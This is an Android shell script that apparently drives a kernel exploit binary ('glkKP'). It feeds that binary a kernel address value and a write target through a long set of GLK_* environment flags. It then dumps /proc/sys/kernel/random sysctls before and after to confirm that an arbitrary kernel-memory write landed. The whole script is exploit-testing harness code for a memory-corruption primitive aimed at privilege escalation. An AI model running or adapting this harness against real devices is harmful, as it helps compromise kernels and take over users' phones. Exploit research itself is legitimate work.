#!/system/bin/sh
# One (value,target) write, then dump every world-readable sysctl in random/ so
# a landed write that clobbers `mode` (EACCES) or `data` (value change) is
# attributable in a single run.
#   $1 = tag  $2 = value  $3 = target
cd /data/local/tmp || exit 1
TAG=${1:-e0}
V=${2:-ffffff8003f6ac44}
T=${3:-ffffff8003bde5e8}
dump() {
    out=""
    for f in boot_id uuid poolsize entropy_avail urandom_min_reseed_secs write_wakeup_threshold; do
        val=$(cat /proc/sys/kernel/random/$f 2>&1)
        out="$out $f=[$val]"
    done
    echo "$out"
}
echo "TAG=$TAG T=$T V=$V"
echo "BEFORE:$(dump)"
env GLK_L5=1 GLK_L5_ORACLE=$V GLK_L5_ORACLE_T=$T GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 400 ./glkKP --load-prebuilt-profile ./profile.bin > /data/local/tmp/em_$TAG.log 2>&1
echo "AFTER :$(dump)"
grep -E 'success=' /data/local/tmp/em_$TAG.log | tail -1
